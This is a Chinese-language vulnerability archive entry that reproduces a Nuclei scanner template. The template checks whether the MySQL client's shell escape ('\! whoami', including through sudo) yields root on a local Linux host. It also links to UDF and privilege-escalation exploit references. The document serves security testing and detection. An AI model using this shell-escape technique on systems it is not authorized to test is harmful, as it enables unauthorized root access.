---
title: 'privesc-mysql: MySQL - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: MySQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-mysql.yaml
biupoc_url: https://poc.biu.life/ti/8LHa0Rhu0QEPXY2qh5sQAFg5sGgsaF4KwNRYDkcw9PxTgc81QrvWAeH8HvtWen4CzpAwEbbwEY0pnELdyTWK3qeh
references:
- https://github.com/1N3/PrivEsc
- https://github.com/1N3/PrivEsc/blob/master/mysql/raptor_udf2.c
- https://medium.com/r3d-buck3t/privilege-escalation-with-mysql-user-defined-functions-996ef7d5ceaf
- https://legalhackers.com/advisories/MySQL-Exploit-Remote-Root-Code-Execution-Privesc-CVE-2016-6662.html
- https://www.exploit-db.com/exploits/23077
- https://www.intruder.io/blog/intruder-vulnerability-bulletin-mysql-privilege-escalation-vulnerabilities
- https://github.com/xl7dev/Exploit/blob/master/Mysql/mysql-chowned.sh
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-mysql.html
- https://michael.orlitzky.com/cves/cve-2018-2773.xhtml
- https://www.adampalmer.me/iodigitalsec/2013/08/13/mysql-root-to-system-root-with-udf-for-windows-and-linux/
- https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/multi/mysql/mysql_udf_payload.md
---

# privesc-mysql: MySQL - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8LHa0Rhu0QEPXY2qh5sQAFg5sGgsaF4KwNRYDkcw9PxTgc81QrvWAeH8HvtWen4CzpAwEbbwEY0pnELdyTWK3qeh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MySQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MySQL is an open-source relational database management system (RDBMS) that uses structured query language (SQL) for managing and manipulating data. It is widely used for web applications and is known for its reliability, ease of use, and performance. MySQL is a popular choice for database-driven applications and is supported on various platforms.

## PoC

```yaml
id: privesc-mysql

info:
  name: MySQL - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    MySQL is an open-source relational database management system (RDBMS) that uses structured query language (SQL) for managing and manipulating data. It is widely used for web applications and is known for its reliability, ease of use, and performance. MySQL is a popular choice for database-driven applications and is supported on various platforms.
  reference:
    - https://gtfobins.github.io/gtfobins/mysql/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,mysql,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      mysql -e '\! whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo mysql -e '\! whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100d230b1d673028ba13c3ab73fee9fd24f3c85048593ac26d8c8e63b2675889fb5022015dbdbb2748696d1049418af0d57d5fc3772e3bde116445d71181fe2e05987bb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-mysql-mysql-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-mysql-mysql-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-mysql.yaml
- https://github.com/1N3/PrivEsc
- https://github.com/1N3/PrivEsc/blob/master/mysql/raptor_udf2.c
- https://medium.com/r3d-buck3t/privilege-escalation-with-mysql-user-defined-functions-996ef7d5ceaf
- https://legalhackers.com/advisories/MySQL-Exploit-Remote-Root-Code-Execution-Privesc-CVE-2016-6662.html
- https://www.exploit-db.com/exploits/23077
- https://www.intruder.io/blog/intruder-vulnerability-bulletin-mysql-privilege-escalation-vulnerabilities
- https://github.com/xl7dev/Exploit/blob/master/Mysql/mysql-chowned.sh
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-mysql.html
- https://michael.orlitzky.com/cves/cve-2018-2773.xhtml
- https://www.adampalmer.me/iodigitalsec/2013/08/13/mysql-root-to-system-root-with-udf-for-windows-and-linux/
- https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/exploit/multi/mysql/mysql_udf_payload.md
